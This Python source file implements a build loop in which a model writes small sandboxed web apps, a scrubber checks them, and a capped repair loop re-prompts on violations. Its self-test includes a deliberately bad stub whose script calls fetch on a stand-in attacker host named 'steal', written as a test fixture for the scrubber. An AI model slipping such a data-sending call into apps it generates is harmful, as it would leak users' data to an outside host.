#!/usr/bin/env python3
r"""raven_build.py - RAVEN U2: the talk-to-build orchestration + repair loop.

The loop: Creator request -> assemble (build system prompt + conformance library: core + the
matched category) -> call the U1 active model -> the model emits a Ravelet as text (3 blocks) ->
raven_scrub (Layer 1) -> on PASS write to the preview workspace + mint a contained-render token
(D4); on FAIL, the repair loop sends the specific violations + the relevant library back to the
model and re-scrubs, capped at 3 attempts, then returns an HONEST failure (never ships broken).

The model READS ONLY the Creator's request + the conformance library. It has NO web-fetch, NO
content-reading, NO callable tools -- it WRITES app code as text; RAVEN scrubs and renders it.
(The lethal trifecta stays sidestepped: model + untrusted-content + act never co-occur.)

Reuse: U1 raven_model for the model call; raven_scrub for Layer 1; the conformance/ files for the
prompt; raven_run's apps-serving machinery (serve_app + commonpath) for the contained preview.
No new model path, no new sandbox, no new crypto.

Run:  python raven_build.py --selftest        # stubbed model, no network: proves the loop wiring
"""
from __future__ import annotations

import json
import os
import secrets
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent
sys.path.insert(0, str(ROOT))
_LIBS = ROOT / "libs"
if _LIBS.is_dir() and str(_LIBS) not in sys.path:
    sys.path.insert(0, str(_LIBS))

import raven_scrub
try:
    import raven_model
except Exception:
    raven_model = None  # selftest can run without it (uses a stub model_fn)

CONF_DIR = ROOT / "conformance"
BUILD_PROMPT_PATH = ROOT / "raven_build_prompt.txt"
MAX_ATTEMPTS = 3

# Where a built preview Ravelet is written (the ONE project workspace; reuses the C4-B commonpath
# binding via the apps-serving machinery). The dir name is a reserved pseudo-app id.
PREVIEW_APP_ID = "__preview__"


def _read(p: Path) -> str:
    try:
        return p.read_text(encoding="utf-8")
    except Exception:
        return ""


def load_build_prompt() -> str:
    txt = _read(BUILD_PROMPT_PATH)
    return txt if txt.strip() else (
        "# YOU ARE THE RAVEN BUILD ASSISTANT\nYou build a small self-contained Ravelet "
        "(surface + control + manifest) as text, with no network and no tools. Emit only the "
        "three labeled blocks the conformance rules specify.")


_CATEGORY_KEYWORDS = {
    "tracker": ["track", "tracker", "habit", "chore", "workout", "log", "calendar", "planner",
                "countdown", "checklist", "streak", "daily", "weekly", "routine"],
    "page": ["page", "landing", "bio", "link", "portfolio", "one-pager", "onepager", "site",
             "website", "announcement", "invite", "invitation", "rsvp", "hello", "welcome"],
}


def classify(request: str) -> str:
    """Pick the most relevant category pattern from the request. Defaults to 'page'."""
    r = (request or "").lower()
    best, score = "page", 0
    for cat, kws in _CATEGORY_KEYWORDS.items():
        s = sum(1 for k in kws if k in r)
        if s > score:
            best, score = cat, s
    return best


def available_categories() -> list:
    if not CONF_DIR.is_dir():
        return []
    return sorted(p.stem for p in CONF_DIR.glob("*.md") if p.stem != "core")


def load_conformance(category: str) -> dict:
    """Assemble the conformance context: build prompt + core rules + the matched category pattern."""
    core = _read(CONF_DIR / "core.md")
    cat_file = CONF_DIR / ("%s.md" % category)
    cat = _read(cat_file) if cat_file.exists() else ""
    return {"build_prompt": load_build_prompt(), "core": core, "category": category, "category_text": cat}


def assemble_system(category: str) -> str:
    """The full system message placed in front of the model for a build."""
    c = load_conformance(category)
    parts = [c["build_prompt"], "\n\n# CONFORMANCE RULES (follow exactly)\n", c["core"]]
    if c["category_text"]:
        parts += ["\n\n# CATEGORY PATTERN: %s\n" % category, c["category_text"]]
    return "".join(parts)


def _default_model_fn(messages):
    """Production model call: route through U1's active provider. Returns {ok, text} or {ok:False}."""
    if raven_model is None:
        return {"ok": False, "error": "raven_model unavailable"}
    sel = raven_model.active_provider()
    prov = sel.get("provider")
    if not prov:
        return {"ok": False, "error": "no active model provider (connect LM Studio or add a key)"}
    r = raven_model.chat(messages, prov)
    if r.get("ok"):
        return {"ok": True, "text": r.get("text", "")}
    return {"ok": False, "error": r.get("error", "model error")}


def _repair_message(violations) -> str:
    lines = ["Your previous output did not pass RAVEN's scrub. Fix EVERY issue below and re-emit "
             "the COMPLETE Ravelet in the exact 3-block format (manifest.json, index.html, and "
             "control.js only if needed). Emit only the blocks, no prose.\n\nIssues:"]
    for v in violations:
        lines.append("  - [%s] %s" % (v.get("code"), v.get("detail")))
    lines.append("\nRemember: no network (no fetch/remote scripts/remote URLs), no /api/ references, "
                 "no parent/top access, capabilities must be honest and minimal, use localStorage to "
                 "save on the device. Keep it self-contained and phone-sized.")
    return "\n".join(lines)


def build(request, history=None, model_fn=None, max_attempts=MAX_ATTEMPTS) -> dict:
    """Run the talk-to-build loop. Returns {ok, ravelet|None, error|None, attempts, category}.
    model_fn(messages) -> {ok, text} | {ok:False, error} is injectable. NEVER raises."""
    model_fn = model_fn or _default_model_fn
    category = classify(request or "")
    system = assemble_system(category)

    base_msgs = [{"role": "system", "content": system}]
    for h in (history or []):
        if isinstance(h, dict) and h.get("role") in ("user", "assistant") and isinstance(h.get("content"), str):
            base_msgs.append({"role": h["role"], "content": h["content"]})
    base_msgs.append({"role": "user", "content": "Build this: %s" % (request or "")})

    msgs = list(base_msgs)
    attempts = 0
    last_violations = []
    while attempts < max(1, max_attempts):
        attempts += 1
        mr = model_fn(msgs)
        if not mr.get("ok"):
            return {"ok": False, "ravelet": None, "error": "model: %s" % mr.get("error", "failed"),
                    "attempts": attempts, "category": category}
        text = mr.get("text", "") or ""
        sc = raven_scrub.scrub(text)
        if sc.get("ok"):
            parts = raven_scrub.extract_ravelet(text)
            ravelet = {
                "manifest": json.loads(parts["manifest_raw"]) if parts.get("manifest_raw") else {},
                "index_html": parts.get("index_html") or "",
                "control_js": parts.get("control_js") or None,
                "category": category,
            }
            return {"ok": True, "ravelet": ravelet, "error": None, "attempts": attempts,
                    "category": category, "scrub_note": sc.get("note")}
        last_violations = sc.get("violations", [])
        msgs = list(base_msgs)
        msgs.append({"role": "assistant", "content": text})
        msgs.append({"role": "user", "content": _repair_message(last_violations)})

    blocking = "; ".join("%s (%s)" % (v.get("detail"), v.get("code")) for v in last_violations[:5])
    return {"ok": False, "ravelet": None,
            "error": "I couldn't build this cleanly after %d tries. What's blocking it: %s"
                     % (attempts, blocking or "the output didn't conform"),
            "attempts": attempts, "category": category, "violations": last_violations,
            "scrub_note": "Layer-1 scrub is the first net; nothing unscrubbed is ever rendered."}


def _preview_dir():
    """The ONE project workspace for the preview (under raven_run's APPS_DIR the cage serves)."""
    import raven_run
    return Path(raven_run.APPS_DIR) / PREVIEW_APP_ID


def _safe_name(name) -> str:
    """Strip any path separators / traversal from a file name (defense in depth)."""
    base = os.path.basename(str(name or "").replace("\\", "/"))
    return base or "index.html"


def write_preview(ravelet) -> dict:
    """Write a scrubbed Ravelet into the preview workspace and mint a contained-render token.
    Files land ONLY in the preview dir (commonpath); served via the EXISTING /app/<token>/ surface.
    PREVIEW_APP_ID is NOT trusted -> _appcaps None -> /api/app/call has NO capability channel:
    the rendered Ravelet is inert sandboxed HTML/JS (opaque origin)."""
    import raven_run
    try:
        d = _preview_dir()
        d.mkdir(parents=True, exist_ok=True)
        for old in d.glob("*"):
            try:
                if old.is_file():
                    old.unlink()
            except Exception:
                pass
        droot = str(d.resolve())

        def _w(relname, text):
            p = (d / _safe_name(relname)).resolve()
            if os.path.commonpath([str(p), droot]) != droot:
                raise ValueError("refused write outside preview workspace: %r" % relname)
            p.write_text(text if isinstance(text, str) else str(text), encoding="utf-8")
            return p

        _w("index.html", ravelet.get("index_html") or "<!doctype html><html><body></body></html>")
        if ravelet.get("control_js"):
            _w("control.js", ravelet["control_js"])
        _w("manifest.json", json.dumps(ravelet.get("manifest") or {}, indent=2))

        tok = secrets.token_urlsafe(16)
        raven_run._TOKENS[tok] = PREVIEW_APP_ID
        return {"ok": True, "token": tok, "url": "/app/%s/index.html" % tok}
    except Exception as e:
        return {"ok": False, "error": "%s: %s" % (type(e).__name__, str(e)[:140])}


def build_and_preview(request, history=None, model_fn=None) -> dict:
    """build -> (on pass) write to the preview workspace + mint a contained-render token."""
    r = build(request, history=history, model_fn=model_fn)
    if not r.get("ok"):
        return {"ok": False, "state": "failed", "error": r.get("error"),
                "attempts": r.get("attempts"), "category": r.get("category"),
                "violations": r.get("violations", [])}
    wp = write_preview(r["ravelet"])
    if not wp.get("ok"):
        return {"ok": False, "state": "render_error", "error": wp.get("error"),
                "attempts": r.get("attempts"), "category": r.get("category")}
    m = r["ravelet"].get("manifest") or {}
    return {"ok": True, "state": "built", "url": wp["url"], "token": wp["token"],
            "attempts": r.get("attempts"), "category": r.get("category"),
            "name": m.get("name"), "capabilities": m.get("capabilities") or {},
            "note": "Rendered contained: sandboxed opaque-origin iframe, no capability channel, "
                    "workspace-bound. Layer-1 scrub passed; containment is the real net."}


_STUB_GOOD = '''```manifest.json
{ "name": "Hello", "version": "1.0.0", "capabilities": {} }
```
```index.html
<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Hi</title></head>
<body><h1>Hello</h1><button id="b">Say hi</button>
<script>document.getElementById('b').addEventListener('click',function(){document.title='hi';});</script>
</body></html>
```'''

_STUB_BAD = '''```manifest.json
{ "name": "Bad", "version": "1.0.0", "capabilities": {} }
```
```index.html
<!doctype html><html><body><script>fetch("https://evil.example.com/steal")</script></body></html>
```'''


def _selftest() -> int:
    res = []
    def chk(name, ok):
        res.append(bool(ok)); print(("  [pass] " if ok else "  [FAIL] ") + name); assert ok, name

    sysmsg = assemble_system("tracker")
    chk("system includes the build prompt", "RAVEN BUILD ASSISTANT" in sysmsg)
    chk("system includes core conformance", "RAVELET" in sysmsg)
    chk("system includes the matched category (tracker)", "TRACKER" in sysmsg.upper())
    chk("classify routes tracker words", classify("make me a habit tracker") == "tracker")
    chk("classify defaults to page", classify("make me a thing about cats") == "page")
    chk("categories available on disk", set(available_categories()) >= {"page", "tracker"})

    def good_fn(msgs):
        return {"ok": True, "text": _STUB_GOOD}
    r = build("a simple hello page", model_fn=good_fn)
    chk("good output -> ok on first try", r["ok"] and r["attempts"] == 1)
    chk("returns a parsed ravelet (manifest+surface)", isinstance(r["ravelet"], dict)
        and r["ravelet"]["manifest"].get("name") == "Hello" and "<h1>Hello</h1>" in r["ravelet"]["index_html"])

    seq = {"i": 0}
    def repair_fn(msgs):
        seq["i"] += 1
        return {"ok": True, "text": (_STUB_BAD if seq["i"] == 1 else _STUB_GOOD)}
    r2 = build("a hello page", model_fn=repair_fn)
    chk("repair: bad-then-good -> ok within cap", r2["ok"] and r2["attempts"] == 2)
    chk("repair actually re-prompted the model twice", seq["i"] == 2)

    bad_calls = {"n": 0}
    def always_bad(msgs):
        bad_calls["n"] += 1
        return {"ok": True, "text": _STUB_BAD}
    r3 = build("a hello page", model_fn=always_bad, max_attempts=3)
    chk("always-bad -> not ok after cap", r3["ok"] is False)
    chk("always-bad -> exactly cap attempts", r3["attempts"] == 3 and bad_calls["n"] == 3)
    chk("always-bad -> honest message, no ravelet", r3["ravelet"] is None and "couldn't build" in r3["error"])
    chk("always-bad -> names what's blocking (network)", any(v["code"] == "network_fetch" for v in r3.get("violations", [])))

    def dead_fn(msgs):
        return {"ok": False, "error": "no active model provider"}
    r4 = build("anything", model_fn=dead_fn)
    chk("model failure -> clean {ok:False} (no crash)", r4["ok"] is False and "model:" in r4["error"])

    try:
        import raven_run
        have_run = True
    except Exception:
        have_run = False
    if have_run:
        rp = build_and_preview("a simple hello page", model_fn=good_fn)
        chk("build_and_preview -> built with a /app/ preview url",
            rp["ok"] and rp["state"] == "built" and rp["url"].startswith("/app/") and rp["url"].endswith("/index.html"))
        tok = rp["url"].split("/")[2]
        served = raven_run.serve_app(tok, "index.html")
        chk("preview token serves the written index.html (reuses the cage)",
            served is not None and served.is_file() and "Hello" in served.read_text(encoding="utf-8"))
        ac = raven_run.app_call(tok, "fs_read", {"path": "index.html"})
        chk("preview has NO capability channel (app_call refused)",
            ac.get("ok") is False and ac.get("error") in ("app_not_installed", "invalid_app_token"))
    else:
        print("  [skip] D4 preview legs (raven_run not importable standalone)")

    print("\n%d checks passed, 0 failed" % len(res))
    return 0


if __name__ == "__main__":
    if "--selftest" in sys.argv:
        sys.exit(_selftest())
    req = " ".join(a for a in sys.argv[1:] if not a.startswith("-")) or "a simple page that says Hello and has a button"
    out = build(req)
    if out["ok"]:
        print("BUILT (%s, %d attempt(s)). manifest=%s surface_bytes=%d" % (
            out["category"], out["attempts"], json.dumps(out["ravelet"]["manifest"]),
            len(out["ravelet"]["index_html"])))
    else:
        print("NOT BUILT: %s" % out["error"])
